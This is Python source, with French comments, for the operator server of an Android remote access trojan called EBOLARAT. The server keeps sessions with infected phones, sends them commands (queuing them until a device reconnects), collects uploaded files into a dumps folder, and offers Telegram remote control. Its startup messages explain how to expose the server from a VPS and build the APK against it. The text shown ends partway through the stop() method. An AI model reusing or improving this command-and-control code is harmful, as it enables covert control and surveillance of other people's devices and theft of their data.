#!/usr/bin/python
# -*- coding: utf-8 -*-
"""
 - Multi-client server module.

Architecture (threading, un ClientSession par connexion):
    MultiClientServer
        - boucle accept() : pour chaque nouvelle connexion TCP, cree un ClientSession
        - SessionManager (thread-safe) : Map<sessionId, ClientSession> + Map<clientId, sessionId>
    ClientSession
        - encapsule socket + clientId + sessionId + etat + thread lecteur
        - thread lecteur : lit les frames [len4][header JSON][payload], route via CommandRouter
        - ecriture thread-safe via un verrou (plus de writer thread dedie)
    CommandRouter
        - relie une action entrante au bon handler de la session cible

Protocole de frame (longueur-prefixed + JSON header):
    [4 octets : longueur du header JSON, big-endian]
    [N octets   : header JSON UTF-8]
    [M octets   : payload optionnel (binaire ou texte)]

Header JSON exemple:
    {"clientId":"<deviceId>","sessionId":"<uuid>","action":"hello",
     "type":"command","payloadLength":0,"ts":1234567890}

Handshake:
    Client des la connexion -> {"action":"hello","clientId":"<deviceId>","info":{...}}
    Serveur repond            -> {"action":"hello-ack","sessionId":"<uuid>","status":"ok"}

Auth (optionnel, recommande):
    Definir EBOLARAT_TOKEN (env) ou --token (CLI). Le client doit alors envoyer
    {"token":"<secret>"} dans son hello. Les clientId dupliques sans token valide
    sont rejetes (anti-spoofing).

Securite / robustesse (ajouts):
    - MAX_SESSIONS          : plafond sessions concurrentes
    - MAX_PAYLOAD_SIZE      : cap payloadLength (anti-DoS memoire)
    - MAX_HEADER_SIZE       : cap header length
    - TCP_NODELAY           : latence interactive
    - read_exact            : buffer prealloue (anti O(n^2))
    - accept_loop           : try/except autour de session.start() (evite mort silencieuse)
"""

import socket
import threading
import json
import struct
import uuid
import time
import sys
import os
import traceback
import base64
import binascii
import itertools
import hmac
import re
import shutil
from collections import deque
from queue import Queue, Empty   # Empty encore importe pour compat si besoin

try:
    from utils import stdOutput
except ImportError:
    # [FIX] signature robuste (args/kwargs), ne casse plus si appele avec args
    def stdOutput(*_args, **_kwargs):
        return ""

# [FIX v20] console Windows (cp1252/cp850) : remplacer les caracteres non
# encodables (emojis/Unicode des notifications, noms d'operateurs...) au lieu
# de lever UnicodeEncodeError, qui pouvait tuer le thread lecteur d'une session
# et donc fermer la session juste apres certaines reponses client.
try:
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(errors="replace")
    if hasattr(sys.stderr, "reconfigure"):
        sys.stderr.reconfigure(errors="replace")
except Exception:
    pass

# ---------------------------------------------------------------------------
# Constantes de protocole
# ---------------------------------------------------------------------------
HEADER_LEN_FORMAT = "!I"          # 4 octets, big-endian, unsigned int
HEADER_LEN_SIZE = 4
ENCODING = "utf-8"

# [FIX] Bornes de securite (evitent DoS memoire + thread-zombie)
MAX_HEADER_SIZE = 1 * 1024 * 1024        # 1 MiB — largement suffisant pour un header JSON
MAX_PAYLOAD_SIZE = 16 * 1024 * 1024      # 16 MiB
MAX_SESSIONS = 500                       # plafond sessions concurrentes
RECV_CHUNK = 65536                       # taille max d'un recv par iteration

STATE_CONNECTING = "CONNECTING"
STATE_AUTHENTICATED = "AUTHENTICATED"
STATE_ACTIVE = "ACTIVE"
STATE_DISCONNECTED = "DISCONNECTED"

DEFAULT_PORT = 3389
DEFAULT_HOST = "0.0.0.0"

# [FIX] Timeouts : un client qui ne fait pas son handshake est coupe,
#        et une session sans activite depuis IDLE_TIMEOUT est nettoyee par le reaper.
HANDSHAKE_TIMEOUT = 15.0          # secondes pour recevoir le hello
IDLE_TIMEOUT = float(os.environ.get("EBOLARAT_IDLE_TIMEOUT", "600"))  # 10 min par defaut

# [FIX] Heartbeat serveur -> client : ping periodique aux sessions ACTIVE.
# Le client repond "pong" ; seule la RECEPTION d'une frame rafraichit last_activity.
HEARTBEAT_INTERVAL = float(os.environ.get("EBOLARAT_HEARTBEAT_INTERVAL", "30"))
# [FIX] Reconnexion : sans token, une session du meme clientId inactive depuis plus
# de RECONNECT_GRACE secondes est consideree zombie et remplacee par la nouvelle.
# [FIX v20] 3 s au lieu de 10 s : la reconnexion automatique du client (toutes
# les ~1 s) est acceptee beaucoup plus vite sans attendre 10 s.
RECONNECT_GRACE = float(os.environ.get("EBOLARAT_RECONNECT_GRACE", "3"))

# [FIX v21] Commandes envoyees pendant une coupure/veille du client (reseau
# coupe, app gelee par la ROM...) : conservees en attente et envoyees
# automatiquement des le hello-ack de la reconnexion suivante.
PENDING_COMMAND_TTL = float(os.environ.get("EBOLARAT_PENDING_CMD_TTL", "120"))
PENDING_COMMANDS_MAX = 20

# [FIX v23] Robustesse reseau / stockage :
# - SO_SNDTIMEO : un client qui ne lit plus ne doit pas bloquer indefiniment
#   le thread appelant (sendall sans timeout apres le handshake) ;
# - transferts partiels (.part) abandonnes : nettoyes apres FILE_TRANSFER_TTL ;
# - historique : on conserve davantage que 500 caracteres par entree ;
# - EBOLARAT_REQUIRE_TOKEN=1 : refuser de demarrer sans token (opt-in, pour ne
#   pas casser les installations existantes ou le token est vide).
SEND_TIMEOUT = float(os.environ.get("EBOLARAT_SEND_TIMEOUT", "30"))
FILE_TRANSFER_TTL = float(os.environ.get("EBOLARAT_FILE_TTL", "600"))
HISTORY_ENTRY_MAX_CHARS = int(os.environ.get("EBOLARAT_HISTORY_MAX_CHARS", "2000"))
REQUIRE_TOKEN = (os.environ.get("EBOLARAT_REQUIRE_TOKEN", "").strip().lower()
                 in ("1", "true", "yes", "on", "oui"))
PART_SWEEP_INTERVAL = 60.0


def _set_send_timeout(conn, seconds):
    """Applique SO_SNDTIMEO (n'affecte que send*, pas recv* du thread lecteur).

    Utilise l'option socket du noyau car conn.settimeout() est partage entre
    les threads lecture et ecriture : le modifier ici perturberait le recv.
    """
    try:
        if seconds is None or float(seconds) <= 0:
            return
        secs = max(1, int(float(seconds)))
        if os.name == "nt":
            # Windows attend un DWORD en millisecondes.
            conn.setsockopt(socket.SOL_SOCKET, socket.SO_SNDTIMEO, secs * 1000)
        else:
            conn.setsockopt(socket.SOL_SOCKET, socket.SO_SNDTIMEO,
                            struct.pack("ll", secs, 0))
    except Exception:
        pass

# [FIX] Verrou d'affichage : evite que les threads lecteurs ecrivent en meme temps
#       que le prompt CLI (lignes melangees).
_PRINT_LOCK = threading.Lock()

# [FIX] Ordre deterministe des sessions (#1, #2...) : time.time() peut renvoyer
# le meme timestamp pour plusieurs sessions creees dans le meme tick.
_SESSION_SEQ = itertools.count(1)

DUMP_DIR = "Dumps"


# ===========================================================================
# Outils de framing
# ===========================================================================
def build_frame(client_id, session_id, action, ftype="command", payload=b"",
                extra=None):
    """Construit une frame binaire complete a envoyer."""
    header = {
        "clientId": client_id,
        "sessionId": session_id,
        "action": action,
        "type": ftype,
        "payloadLength": len(payload),
        "ts": int(time.time() * 1000),
    }
    if extra:
        header.update(extra)
    # [FIX] separators compacts (~10-15% de header en moins, gratuit)
    header_bytes = json.dumps(header, separators=(",", ":")).encode(ENCODING)
    header_len = struct.pack(HEADER_LEN_FORMAT, len(header_bytes))
    return header_len + header_bytes + payload


def parse_header(raw):
    """Parse un header JSON brute en dict. Leve ValueError si invalide."""
    # [FIX] erreurs explicites pour log clair cote appelant
    try:
        return json.loads(raw.decode(ENCODING))
    except (UnicodeDecodeError, json.JSONDecodeError) as e:
        raise ValueError(f"header JSON invalide: {e}")


def read_exact(sock, n):
    """
    Lit exactement n octets sur une socket (bloquant).
    Retourne b'' si fermeture ou erreur.

    [FIX] Utilise recv_into + buffer prealloue (memoryview) -> O(n), pas O(n^2).
    """
    if n == 0:
        return b""
    buf = bytearray(n)
    view = memoryview(buf)
    got = 0
    try:
        while got < n:
            r = sock.recv_into(view[got:], min(RECV_CHUNK, n - got))
            if r == 0:
                return b""
            got += r
    except (socket.timeout, socket.error):
        return b""
    return bytes(buf)


# ===========================================================================
# SessionManager : registre thread-safe des sessions
# ===========================================================================
class SessionManager:
    def __init__(self):
        self._sessions = {}          # sessionId -> ClientSession
        self._client_to_session = {} # clientId -> sessionId (derniere session active)
        self._lock = threading.Lock()

    def add(self, session):
        with self._lock:
            self._sessions[session.session_id] = session
            # [FIX] ne pas mapper client_id=None : le handshake n'a pas encore eu lieu.
            #       Le mapping est pose par bind_client() apres authentification.
            if session.client_id is not None:
                self._client_to_session[session.client_id] = session.session_id

    def bind_client(self, session):
        """Associe (ou met a jour) clientId -> sessionId apres le handshake."""
        with self._lock:
            if session.client_id is not None:
                self._client_to_session[session.client_id] = session.session_id

    def get(self, session_id):
        with self._lock:
            return self._sessions.get(session_id)

    def get_by_client(self, client_id):
        with self._lock:
            sid = self._client_to_session.get(client_id)
            if sid is None:
                return None
            return self._sessions.get(sid)

    def remove(self, session_id):
        with self._lock:
            session = self._sessions.pop(session_id, None)
            if session is not None:
                # supprime le mapping client uniquement si c'est la session enregistree
                cur = self._client_to_session.get(session.client_id)
                if cur == session_id:
                    self._client_to_session.pop(session.client_id, None)
            return session

    def find_by_session_prefix(self, ref):
        """Retourne les sessions dont le sessionId correspond exactement ou par prefixe."""
        ref = (ref or "").strip().lower()
        if not ref:
            return []
        with self._lock:
            sessions = list(self._sessions.values())
        exact = [s for s in sessions if s.session_id.lower() == ref]
        if exact:
            return exact
        return [s for s in sessions if s.session_id.lower().startswith(ref)]

    def find_by_client_prefix(self, ref):
        """Retourne les sessions dont le clientId correspond exactement ou par prefixe."""
        ref = (ref or "").strip().lower()
        if not ref:
            return []
        with self._lock:
            sessions = list(self._sessions.values())
        exact = [s for s in sessions if s.client_id and s.client_id.lower() == ref]
        if exact:
            return exact
        return [s for s in sessions if s.client_id and s.client_id.lower().startswith(ref)]

    def list_sessions(self):
        with self._lock:
            return list(self._sessions.values())

    def count(self):
        with self._lock:
            return len(self._sessions)

    def contains(self, session_id):
        with self._lock:
            return session_id in self._sessions


# ===========================================================================
# ClientSession : une connexion client complete et isolee
# ===========================================================================
class ClientSession:
    def __init__(self, conn, addr, manager, server):
        self.conn = conn
        self.addr = addr
        self.manager = manager
        self.server = server

        self.session_id = str(uuid.uuid4())
        self.client_id = None            # renseigne apres handshake
        self.device_info = {}
        self.state = STATE_CONNECTING
        self.connected_at = time.time()
        self.diag = ""
        # [FIX] numero d'ordre stable (ordre d'acceptation) pour `sessions`/`#n`
        self.seq = next(_SESSION_SEQ)
        self.last_activity = time.time()
        # [FIX] historique isole par session (exigence : ses propres logs)
        self.history = deque(maxlen=200)

        self._send_lock = threading.Lock()
        self._stop = threading.Event()
        self._reader_thread = None
        # [FIX] transferts de fichiers volumineux en morceaux (video/audio) :
        # id de transfert -> etat (fichier temporaire, taille attendue, recus).
        self.file_transfers = {}
        self._file_lock = threading.Lock()
        # [FIX] writer thread supprime : jamais utilise (write_async jamais appele),
        #        send_frame est deja thread-safe via _send_lock -> 1 thread/client economise

    # --- cycle de vie -------------------------------------------------------
    def start(self):
        self._reader_thread = threading.Thread(target=self._read_loop, daemon=True,
                                               name=f"reader-{self.session_id[:8]}")
        self._reader_thread.start()
        self.manager.add(self)
        with _PRINT_LOCK:
            print(stdOutput("info") +
                  f"Session creee sessionId={self.session_id} addr={self.addr}")
        self.server._emit_event({"type": "session_created", "session": self})

    def stop(self):
        if self._stop.is_set():
            return
        self._stop.set()
        self.state = STATE_DISCONNECTED
        # [FIX] timeout sur shutdown : evite un recv() qui reste bloque si shutdown echoue
        try:
            self.conn.settimeout(2.0)
        except Exception:
            pass
        try:
            self.conn.shutdown(socket.SHUT_RDWR)
        except Exception:
            pass
        try:
            self.conn.close()
        except Exception:
            pass
        # [FIX] supprime les transferts partiels si la session tombe en cours d'envoi.
        try:
            with self._file_lock:
                for st in self.file_transfers.values():
                    try:
                        st["fh"].close()
                    except Exception:
                        pass
                    try:
                        os.remove(st["tmp"])
                    except Exception:
                        pass
                self.file_transfers.clear()
        except Exception:
            pass
        self.manager.remove(self.session_id)
        # [FIX] si cette session etait le terminal actif, on libere le pointeur
        # MAIS on memorise le clientId : a sa reconnexion, le serveur re-selectionne
        # automatiquement la nouvelle session (l'operateur garde son terminal actif).
        with self.server._active_lock:
            if self.server.active_session is self:
                self.server.active_session = None
                if self.client_id:
                    self.server._active_client_id = self.client_id
        with _PRINT_LOCK:
            print(stdOutput("info") +
                  f"Session fermee sessionId={self.session_id} clientId={self.client_id}")
        self.server._emit_event({"type": "session_closed", "session": self})

    def is_alive(self):
        return not self._stop.is_set() and self.state != STATE_DISCONNECTED

    # --- envoi --------------------------------------------------------------
    def send_frame(self, client_id, session_id, action, ftype="command",
                   payload=b"", extra=None):
        """Envoie une frame de maniere thread-safe (unique chemin d'ecriture)."""
        if self._stop.is_set():
            return False
        frame = build_frame(client_id, session_id, action, ftype, payload, extra)
        try:
            with self._send_lock:
                self.conn.sendall(frame)
            # [FIX] envoyer ne prouve pas que le client est vivant : on ne rafraichit
            # PLUS last_activity ici (seule la reception d'une frame le fait, ex: pong).
            return True
        except Exception as e:
            print(stdOutput("error") + f"send_frame erreur session={self.session_id}: {e}")
            self.stop()
            return False

    def send_ping(self):
        """[FIX] Heartbeat : envoie une frame ping au client (sans toucher last_activity)."""
        if not self.is_alive() or self.state != STATE_ACTIVE:
            return False
        return self.send_frame(self.client_id or "", self.session_id, "ping",
                               "command", b"")

    def send_text(self, text, action="cmd", ftype="command"):
        return self.send_frame(self.client_id or "", self.session_id, action,
                               ftype, text.encode(ENCODING))

    def _send_error(self, action, reason):
        """Envoie une frame d'erreur best-effort, sans lever."""
        # [FIX] helper pour signaler proprement un rejet d'handshake / auth
        try:
            frame = build_frame(
                self.client_id or "", self.session_id, action, "error",
                payload=reason.encode(ENCODING)
            )
            with self._send_lock:
                self.conn.sendall(frame)
        except Exception:
            pass

    # --- lecture ------------------------------------------------------------
    def _read_loop(self):
        """Boucle de lecture : lit les frames et les route vers le serveur."""
        try:
            # [FIX] timeout de handshake : un client muet est deconnecte au bout de N secondes
            try:
                self.conn.settimeout(HANDSHAKE_TIMEOUT)
            except Exception:
                pass
            while not self._stop.is_set():
                header_len_bytes = read_exact(self.conn, HEADER_LEN_SIZE)
                if not header_len_bytes:
                    break  # deconnexion propre
                header_len = struct.unpack(HEADER_LEN_FORMAT, header_len_bytes)[0]
                # [FIX] borne header (constante) + log explicite
                if header_len == 0 or header_len > MAX_HEADER_SIZE:
                    print(stdOutput("error") +
                          f"Header trop large ({header_len}), fermeture session={self.session_id}")
                    break
                header_bytes = read_exact(self.conn, header_len)
                if not header_bytes:
                    break
                try:
                    header = parse_header(header_bytes)
                except ValueError as e:
                    print(stdOutput("error") +
                          f"Header invalide session={self.session_id}: {e}")
                    break

                payload_len = header.get("payloadLength", 0)
                # [FIX] validation payloadLength : anti-DoS memoire + anti-thread-zombie
                if not isinstance(payload_len, int) or payload_len < 0 \
                        or payload_len > MAX_PAYLOAD_SIZE:
                    print(stdOutput("error") +
                          f"payloadLength invalide ({payload_len}) session={self.session_id}")
                    break
                payload = b""
                if payload_len > 0:
                    payload = read_exact(self.conn, payload_len)
                    if not payload:
                        # read_exact a renvoye b'' -> socket fermee ou timeout
                        break

                self.last_activity = time.time()
                if header.get("clientId"):
                    self.client_id = header.get("clientId", self.client_id)
                if self.state == STATE_CONNECTING and header.get("action") == "hello":
                    # [FIX] passer aussi le payload : le client y place "info" (model, sdk...)
                    self._handle_handshake(header, payload)
                    if not self.is_alive():
                        break
                    # [FIX] handshake OK -> plus de timeout socket (gestion par le reaper)
                    try:
                        self.conn.settimeout(None)
                    except Exception:
                        pass
                else:
                    # Route vers le serveur (qui selectionne le terminal actif ou diffuse)
                    # [FIX v20] isolation par frame : une exception de traitement
                    # (affichage, encodage console, listener, format de reponse...)
                    # ne doit JAMAIS fermer la session TCP. On log et on continue.
                    try:
                        self.server.on_frame_received(self, header, payload)
                    except Exception as e:
                        print(stdOutput("error") +
                              f"Traitement frame action={header.get('action', '?')} "
                              f"session={self.session_id} : {e} (session conservee)")
                        traceback.print_exc()
        except Exception as e:
            if not self._stop.is_set():
                print(stdOutput("error") +
                      f"Read loop erreur session={self.session_id}: {e}")
                traceback.print_exc()
        finally:
            self.stop()

    def _handle_handshake(self, header, payload=b""):
        # [FIX] le client Android place info/token dans le payload JSON du hello
        body = {}
        if payload:
            try:
                body = json.loads(payload.decode(ENCODING))
            except (UnicodeDecodeError, json.JSONDecodeError):
                body = {}
        if not isinstance(body, dict):
            body = {}

        client_id = (header.get("clientId") or body.get("clientId")
                     or str(uuid.uuid4()))
        token = header.get("token") or body.get("token")

        # [FIX] Auth token optionnelle (env EBOLARAT_TOKEN ou --token)
        if self.server.auth_token:
            # [FIX v23] comparaison a temps constant
            valid = (isinstance(token, str) and
                     hmac.compare_digest(token, str(self.server.auth_token)))
            if not valid:
                self._send_error("hello-nack", "invalid token")
                with _PRINT_LOCK:
                    print(stdOutput("warning") +
                          f"Rejet clientId={client_id} : token invalide")
                self.stop()
                return
        elif token:
            # client envoie un token mais serveur non configure -> warn, on continue
            with _PRINT_LOCK:
                print(stdOutput("warning") +
                      f"Client {client_id} envoie un token mais aucun EBOLARAT_TOKEN n'est configure")

        # [FIX] Anti-spoofing : rejeter un clientId deja connecte (sauf reconnexion
        #        legitime prouvee par token valide -> dans ce cas on kick l'ancienne)
        existing = self.manager.get_by_client(client_id)
        if existing and existing.session_id != self.session_id and existing.is_alive():
            if (self.server.auth_token and isinstance(token, str) and
                    hmac.compare_digest(token, str(self.server.auth_token))):
                with _PRINT_LOCK:
                    print(stdOutput("warning") +
                          f"Reconnexion legitime de clientId={client_id} : kick ancienne session")
                existing.stop()
            elif (time.time() - existing.last_activity) > RECONNECT_GRACE:
                # [FIX] session zombie sans token : le client a disparu (pas de pong,
                # plus d'activite depuis > RECONNECT_GRACE) mais sa session existe
                # encore -> on la remplace par la nouvelle connexion.
                with _PRINT_LOCK:
                    print(stdOutput("warning") +
                          f"Session zombie remplacee pour clientId={client_id} "
                          f"(inactive depuis {time.time() - existing.last_activity:.1f}s)")
                existing.stop()
            else:
                self._send_error("hello-nack",
                                 f"clientId {client_id} already connected")
                with _PRINT_LOCK:
                    print(stdOutput("warning") +
                          f"Rejet clientId={client_id} : deja connecte (pas de token valide)")
                self.stop()
                return

        self.client_id = client_id
        # [FIX] info prioritairement dans le payload, fallback header
        info = body.get("info")
        if not isinstance(info, dict):
            info = header.get("info") if isinstance(header.get("info"), dict) else {}
        self.device_info = info
        # [DIAG] resume envoye par le client (derniere cause de coupure, etat des
        # verrous, cycles du service) : affiche a chaque (re)connexion pour
        # diagnostiquer les deconnexions sans logcat sur le telephone.
        diag = body.get("diag")
        if diag:
            self.diag = str(diag)[:1200]
            with _PRINT_LOCK:
                print(stdOutput("info") +
                      f"Diag clientId={client_id} : {self.diag}")
        # [FIX] enregistrer le mapping clientId -> sessionId seulement maintenant
        self.manager.bind_client(self)
        self.state = STATE_AUTHENTICATED
        ack = build_frame(
            client_id=self.client_id,
            session_id=self.session_id,
            action="hello-ack",
            ftype="ack",
            payload=b"",
            extra={"status": "ok", "sessionId": self.session_id}
        )
        try:
            with self._send_lock:
                self.conn.sendall(ack)
        except Exception as e:
            with _PRINT_LOCK:
                print(stdOutput("error") + f"Handshake ack echec session={self.session_id}: {e}")
            self.stop()
            return
        self.state = STATE_ACTIVE
        with _PRINT_LOCK:
            print(stdOutput("success") +
                  f"Client authentifie clientId={self.client_id} sessionId={self.session_id} "
                  f"model={self.device_info.get('model','?')}")
        # [FIX] reconnexion automatique de l'ancien terminal actif : si le client
        # qui vient de se reconnecter etait le terminal actif avant la coupure,
        # la nouvelle session devient active sans que l'operateur fasse 'use'.
        restored = False
        with self.server._active_lock:
            if (self.server._active_client_id == self.client_id
                    and self.server.active_session is None):
                self.server.active_session = self
                restored = True
        if restored:
            with _PRINT_LOCK:
                print(stdOutput("info") +
                      f"Terminal actif restaure automatiquement: sessionId={self.session_id} "
                      f"clientId={self.client_id}")
        self.server._emit_event({"type": "session_authenticated", "session": self})
        # [FIX v21] livraison des commandes mises en attente pendant la coupure.
        self.server.flush_pending_commands(self)

    # ------------------------------------------------------------------
    # API utilisee par le serveur pour piloter ce terminal
    # ------------------------------------------------------------------
    def send_command(self, command_str):
        """Envoie une commande texte au client (pour le terminal actif selectionne)."""
        return self.send_text(command_str, action="cmd", ftype="command")


# ===========================================================================
# CommandRouter : route les frames recues
# ===========================================================================
class CommandRouter:
    def __init__(self, server):
        self.server = server

    def route(self, session, header, payload):
        action = header.get("action", "").lower()
        client_id = header.get("clientId", "")

        if action == "hello":
            # Deja gere par _handle_handshake, on ignore ici
            return

        # [FIX] Toute reponse est enregistree dans l'historique de SA session et
        # affichee avec le tag du client (actif ou non : envoi direct/broadcast).
        if action == "pong":
            return

        if action == "file-chunk":
            # [FIX] upload en morceaux (video/audio volumineux) : reassemblage
            # incremental cote serveur sans limite de taille.
            self.server.handle_file_chunk(session, header, payload)
            return

        self.server.display_client_response(session, header, payload)


# ===========================================================================
# MultiClientServer : serveur principal
# ===========================================================================
def _stdin_is_console():
    """[FIX] Vrai seulement si stdin est un terminal interactif.
    Sur Windows, sys.stdin.isatty() renvoie True pour NUL (stdin=DEVNULL) ;
    GetConsoleMode permet de distinguer un vrai terminal d'un flux NUL."""
    if os.name == "nt":
        try:
            import ctypes
            import msvcrt
            handle = msvcrt.get_osfhandle(sys.stdin.fileno())
            mode = ctypes.c_uint()
            return bool(ctypes.windll.kernel32.GetConsoleMode(
                ctypes.c_void_p(handle), ctypes.byref(mode)))
        except Exception:
            return False
    try:
        return sys.stdin is not None and sys.stdin.isatty()
    except Exception:
        return False


class MultiClientServer:
    def __init__(self, host=DEFAULT_HOST, port=DEFAULT_PORT, auth_token=None,
                 pending_file=None):
        self.host = host
        self.port = port
        # [FIX] token auth optionnel : env EBOLARAT_TOKEN sinon pas d'auth (warning emis au start)
        self.auth_token = auth_token or os.environ.get("EBOLARAT_TOKEN")
        self.sock = None
        self.manager = SessionManager()
        self.router = CommandRouter(self)
        self._stop = threading.Event()
        self._accept_thread = None
        self._cli_thread = None
        self._reaper_thread = None
        self._heartbeat_thread = None
        # [FIX] timeout d'inactivite configurable via EBOLARAT_IDLE_TIMEOUT
        self.idle_timeout = float(os.environ.get("EBOLARAT_IDLE_TIMEOUT", str(IDLE_TIMEOUT)))

        # Terminal actif selectionne par l'operateur (None = aucun)
        self.active_session = None
        # [FIX] clientId du terminal actif : conserve apres une deconnexion pour
        # re-selectionner automatiquement sa nouvelle session a la reconnexion.
        self._active_client_id = None
        self._active_lock = threading.Lock()
        # [FIX v21] file de commandes en attente : (clientId, commande, timestamp)
        # [FIX v23] persistee sur disque (optionnel) pour survivre au redemarrage.
        self._pending_commands = deque()
        self._pending_lock = threading.Lock()
        self.pending_file = pending_file or os.environ.get("EBOLARAT_PENDING_CMD_FILE") or None
        self._last_part_sweep = 0.0
        self._load_pending_commands()
        # Labels utilisateur : alias (minuscule) -> (clientId, libelle affiche)
        # Le label est lie au clientId : il survit donc aux reconnexions du client.
        self._labels = {}
        self._labels_lock = threading.Lock()
        # [BOT] listeners d'evenements (reponses clients, fichiers sauvegardes,
        # sessions, etat serveur) : utilises par la telecommande Telegram sans
        # modifier le comportement du CLI ni le protocole.
        self._event_listeners = []
        self._event_lock = threading.Lock()

    # --- evenements (telecommande) -----------------------------------------
    def add_event_listener(self, callback):
        """Ajoute un callback appele pour chaque evenement du serveur.

        Le callback est execute depuis le thread emetteur : il doit etre rapide
        et ne jamais bloquer (mettre en file asyncio, etc.).
        """
        if callback is None:
            return
        with self._event_lock:
            if callback not in self._event_listeners:
                self._event_listeners.append(callback)

    def remove_event_listener(self, callback):
        with self._event_lock:
            try:
                self._event_listeners.remove(callback)
            except ValueError:
                pass

    def _emit_event(self, event):
        with self._event_lock:
            listeners = list(self._event_listeners)
        for callback in listeners:
            try:
                callback(event)
            except Exception:
                # un listener defaillant ne doit jamais casser le serveur
                traceback.print_exc()

    # --- file de commandes en attente de reconnexion ------------------------
    def _load_pending_commands(self):
        """[FIX v23] Recharge la file persistee (TTL respecte) au demarrage."""
        if not self.pending_file:
            return
        try:
            if not os.path.isfile(self.pending_file):
                return
            with open(self.pending_file, "r", encoding="utf-8") as fh:
                data = json.load(fh)
            if not isinstance(data, list):
                return
            now = time.time()
            items = []
            for entry in data:
                if not isinstance(entry, dict):
                    continue
                cid = str(entry.get("client_id") or "")
                cmd = str(entry.get("command") or "")
                try:
                    ts = float(entry.get("ts", 0))
                except (TypeError, ValueError):
                    continue
                if not cid or not cmd.strip():
                    continue
                if now - ts > PENDING_COMMAND_TTL:
                    continue
                items.append((cid, cmd, ts))
            items.sort(key=lambda x: x[2])
            if items:
                with self._pending_lock:
                    for item in items[-PENDING_COMMANDS_MAX:]:
                        self._pending_commands.append(item)
                print(stdOutput("info") +
                      f"{len(items[-PENDING_COMMANDS_MAX:])} commande(s) en attente "
                      f"rechargee(s) depuis {self.pending_file}")
        except Exception as e:
            print(stdOutput("warning") + f"File de commandes en attente illisible: {e}")

    def _save_pending_commands_locked(self):
        """Ecrit la file atomiquement. A appeler avec _pending_lock tenu."""
        if not self.pending_file:
            return
        try:
            parent = os.path.dirname(os.path.abspath(self.pending_file))
            if parent:
                os.makedirs(parent, exist_ok=True)
            tmp = f"{self.pending_file}.tmp"
            payload = [{"client_id": cid, "command": cmd, "ts": ts}
                       for cid, cmd, ts in self._pending_commands]
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump(payload, fh, ensure_ascii=False)
            os.replace(tmp, self.pending_file)
        except Exception as e:
            print(stdOutput("warning") +
                  f"Sauvegarde commandes en attente impossible: {e}")

    def _prune_pending_locked(self, now):
        changed = False
        while (self._pending_commands and
               now - self._pending_commands[0][2] > PENDING_COMMAND_TTL):
            self._pending_commands.popleft()
            changed = True
        return changed

    def queue_pending_command(self, client_id, command):
        """[FIX v21] Met une commande en attente pour un client (TTL 120 s)."""
        command = "" if command is None else str(command)
        if not client_id or not command.strip():
            return False
        now = time.time()
        with self._pending_lock:
            self._prune_pending_locked(now)
            if len(self._pending_commands) >= PENDING_COMMANDS_MAX:
                self._pending_commands.popleft()
            self._pending_commands.append((client_id, command, now))
            self._save_pending_commands_locked()
        return True

    def pending_command_count(self):
        now = time.time()
        with self._pending_lock:
            if self._prune_pending_locked(now):
                self._save_pending_commands_locked()
            return len(self._pending_commands)

    def flush_pending_commands(self, session):
        """[FIX v21] Envoie au client qui vient de se reconnecter les commandes
        mises en attente pendant sa coupure. Retourne le nombre envoye."""
        if session is None or not session.is_alive() or not session.client_id:
            return 0
        now = time.time()
        to_send = []
        with self._pending_lock:
            keep = deque()
            for cid, cmd, ts in self._pending_commands:
                if now - ts > PENDING_COMMAND_TTL:
                    continue
                if cid == session.client_id:
                    to_send.append(cmd)
                else:
                    keep.append((cid, cmd, ts))
            self._pending_commands = keep
            self._save_pending_commands_locked()
        sent = 0
        for idx, cmd in enumerate(to_send):
            if session.send_command(cmd):
                sent += 1
            else:
                # socket morte entre-temps : on remet le reste dans l'ordre
                for rest in to_send[idx:]:
                    self.queue_pending_command(session.client_id, rest)
                break
        if sent:
            with _PRINT_LOCK:
                print(stdOutput("info") +
                      f"{sent} commande(s) en attente envoyee(s) apres reconnexion "
                      f"clientId={session.client_id}")
            self._emit_event({"type": "pending_commands_flushed",
                              "session": session, "count": sent})
        return sent

    # --- lancement / arret --------------------------------------------------
    def start(self):
        # [FIX v23] option stricte : refuser de demarrer sans token partage.
        if REQUIRE_TOKEN and not self.auth_token:
            raise RuntimeError(
                "EBOLARAT_REQUIRE_TOKEN=1 mais EBOLARAT_TOKEN n'est pas defini "
                "(definissez un token identique cote serveur et dans l'APK).")
        new_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            # [FIX v23.2] Sous Windows, SO_REUSEADDR autorise DEUX processus a
            # ecouter le meme port (le second volait silencieusement des
            # connexions). SO_EXCLUSIVEADDRUSE rend le conflit explicite.
            if os.name == "nt" and hasattr(socket, "SO_EXCLUSIVEADDRUSE"):
                new_sock.setsockopt(socket.SOL_SOCKET, socket.SO_EXCLUSIVEADDRUSE, 1)
            else:
                new_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            new_sock.bind((self.host, self.port))
            new_sock.listen(128)
        except Exception:
            try:
                new_sock.close()
            except Exception:
                pass
            raise
        self.sock = new_sock
        self._stop.clear()
        self._accept_thread = threading.Thread(target=self._accept_loop, daemon=True,
                                               name="accept-loop")
        self._accept_thread.start()
        # [FIX] reaper : ferme les sessions inactives depuis trop longtemps
        self._reaper_thread = threading.Thread(target=self._reaper_loop, daemon=True,
                                               name="idle-reaper")
        self._reaper_thread.start()
        # [FIX] heartbeat : ping periodique des sessions ACTIVE (ping/pong)
        self._heartbeat_thread = threading.Thread(target=self._heartbeat_loop, daemon=True,
                                                  name="heartbeat")
        self._heartbeat_thread.start()
        print(banner())
        print(stdOutput("success") +
              f"Serveur multiclient ecoute sur {self.host}:{self.port}")
        if not self.auth_token:
            print(stdOutput("warning") +
                  "Aucun EBOLARAT_TOKEN configure : les clientId dupliques sont rejetes "
                  "mais un attaquant peut ouvrir une session s'il gagne la course. "
                  "Definissez EBOLARAT_TOKEN pour activer l'auth.")
        else:
            print(stdOutput("info") + "Auth token active (hello doit contenir 'token').")
        if self.host in ("0.0.0.0", "::", ""):
            print(stdOutput("info") +
                  f"Ecoute sur toutes les interfaces (port TCP {self.port}). "
                  f"Depuis Internet/VPS : ouvrez le port {self.port} dans le pare-feu "
                  f"du serveur et du fournisseur cloud, puis compilez l'APK avec "
                  f"-i <IP_PUBLIQUE_DU_VPS> -p {self.port}.")
        print(stdOutput("info") + "Tapez 'help' pour la liste des commandes serveur.\n")
        self._emit_event({"type": "server_started", "host": self.host, "port": self.port})

    def stop(self):
        # [BOT] idempotent : permet au bot d'arreter/redemarrer proprement.
        if self._stop.is_set() and self.sock is None:
            return
